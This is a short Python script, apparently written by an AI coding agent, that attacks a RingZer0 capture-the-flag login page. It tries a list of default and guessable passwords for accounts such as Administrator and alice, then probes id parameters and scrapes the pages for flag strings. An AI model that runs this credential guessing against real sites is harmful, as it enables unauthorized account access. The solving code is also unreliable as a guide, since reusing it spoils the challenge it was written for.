#!/usr/bin/env python3
import html
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"


def clean(text):
    text = re.sub(r"<script.*?</script>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", html.unescape(text)).strip()


def flags(text):
    return re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(text))


def fetch(op, path="/", data=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    headers = {"User-Agent": "codex-farmer3-login/1.0"}
    if data is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(urllib.parse.urljoin(BASE, path), data=body, headers=headers)
    with op.open(req, timeout=10) as r:
        return r.status, dict(r.headers), r.read().decode("utf-8", errors="replace")


def main():
    cases = [
        ("Administrator", "password"),
        ("Administrator", "Password"),
        ("Administrator", "admin"),
        ("Administrator", "Administrator"),
        ("admin", "password"),
        ("Alice", "alice"),
        ("alice", "alice"),
    ]
    for login, pw in cases:
        jar = http.cookiejar.CookieJar()
        op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
        status, headers, text = fetch(op, "/", {"login": "login", "user##login": login, "user##password": pw})
        c = clean(text)
        print(f"\n=== login={login!r} pw={pw!r} status={status} cookies={[x.name+'='+x.value for x in jar]} invalid={'Invalid credentials' in c} flags={flags(text)}")
        print(c[:900])
        for path in ["/", "/?id=1", "/?id=2", "/?id=22", "/index.php"]:
            status, headers, t2 = fetch(op, path)
            c2 = clean(t2)
            print(f"--- follow {path} invalid={'Invalid credentials' in c2} sign_in={'Sign in' in c2} flags={flags(t2)} len={len(t2)}")
            marker = re.search(r"(FLAG-[A-Za-z0-9_.:-]+|Welcome[^.]{0,120}|Invalid credentials|Administrator[^.]{0,120})", c2)
            if marker:
                print("    marker:", marker.group(0)[:300])


if __name__ == "__main__":
    sys.exit(main())
